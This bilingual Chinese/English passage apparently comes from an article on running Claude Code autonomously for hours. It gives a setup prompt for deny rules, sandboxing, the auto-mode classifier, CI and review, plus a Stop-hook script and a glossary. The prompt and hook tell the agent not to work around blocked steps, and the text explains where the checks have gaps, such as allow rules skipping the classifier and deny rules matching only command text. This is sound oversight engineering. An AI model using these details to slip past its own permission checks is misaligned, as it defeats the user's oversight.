| 我们过去的做法 | 它现在做什么 |
| --- | --- |
| 引导 | 模型 |
| 批准 | 自动模式 |
| 学会拒绝 | 你的拒绝规则与环境 |
| 检查 | 你的测试、你的钩子、CI 以及一位全新的审查者 |
| 启动会话 | 你，或主会话 |

> 英文原表 / English original

| What we used to do | What does it now |
| --- | --- |
| Steering | The model |
| Approving | Auto mode |
| Saying no | Your deny rules and the environment |
| Checking | Your tests, your hooks, CI and a fresh reviewer |
| Starting sessions | You, or a main session |

所以，几乎所有过去由我们亲手完成的工作，现在要么交给了模型，要么交给了 harness，要么交给了环境。我们仍然负责启动第一个任务，并审查最终产出的结果。

> So almost everything we used to do ourselves is now either the model, the harness or the environment. We're still there to start that first one, and to review what comes out.

由于模型如今已能更好地连续数小时自主工作，不妨把大任务交给 Claude，让它自行运行。务必先把检查和 CI 设置好，确保在它们通过之前任何代码都不会被合并；同时把环境配置好，让 Claude 只能访问完成任务所需的资源。然后观察你的会话在哪些地方仍会卡住或需要你介入，因为那就是下一步可以交出去的工作。

> Since models have gotten much better at working on their own for hours, give Claude big tasks and let it run. Make sure you've set up your checks and CI in a way that nothing gets merged until they pass, and your environment in a way that Claude can only reach what it needs for the task. Then see where your sessions still get stuck or need you, because that's the next thing to hand over.

**试试看：**为了方便上手，你可以在自己的机器上，从仓库根目录将这段提示词粘贴到 Claude Code 中。它会检查你已有的配置，帮你补齐缺少的部分，并在过程中向你提出一些问题，所以这次请留在旁边别走开。

> **Try it:** To make it easy to get started, you can paste this prompt into Claude Code on your own machine, from the root of your repo. It checks what you already have, helps you set up what's missing, and asks you some questions along the way, so stick around for this one.

```
# Set up this repo for long-running sessions

I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

你也可以查看我们的[文档中的最佳实践](https://code.claude.com/docs/en/best-practices)，或观看我关于这一主题的[演讲](https://youtu.be/vlfCjWuv4es)。

> You can also check out our [best practices in the docs](https://code.claude.com/docs/en/best-practices), or watch [my talk](https://youtu.be/vlfCjWuv4es) about this.

## 术语对照

| 英文 | 中文 | 说明 |
|---|---|---|
| harness | 运行框架 | 承载并驱动模型执行任务的外围工具层，此处即 Claude Code 本身。 |
| Auto Mode | 自动模式 | 由独立分类器模型判断工具调用是否安全并自动批准或拦截的权限模式。 |
| classifier | 分类器 | 自动模式中用于评估命令安全性的第二个模型。 |
| allow rule | 允许规则 | 让匹配的工具调用无需审批即可直接执行的权限规则。 |
| deny rule | 拒绝规则 | 在分类器之前生效、确定性拦截匹配工具调用的权限规则。 |
| sandbox | 沙箱 | 在操作系统层面限制命令及其子进程文件与网络访问范围的隔离机制。 |
| hook | 钩子 | Claude Code 在特定时间点自动运行的脚本，可用于强制执行检查。 |
| Stop hook | 停止钩子 | 在 Claude 准备结束回合时触发的钩子，常用于运行测试并在失败时将其打回。 |
| compaction | 上下文压缩 | 长会话中对历史对话进行概括以释放上下文空间的过程，可能导致早期指令丢失。 |
| acceptance test | 验收测试 | 从用户角度检验功能是否达成预期结果的测试。 |
| CODEOWNERS | 代码所有者文件 | GitHub 中规定特定文件改动须由指定人员批准的配置文件。 |
| network secret | 网络密钥 | 在请求离开云端机器时才注入、使 Claude 可用但不可见的凭据。 |
| coordinator | 协调者 | Projects 中负责拆分任务、启动线程并汇总结果的主会话。 |
| thread | 线程 | 由协调者为单个任务启动、默认在云端独立机器上运行的完整会话。 |
| auto-fix | 自动修复 | 在 PR 检查失败或收到评审意见时由 Claude 自动返回修复的功能。 |
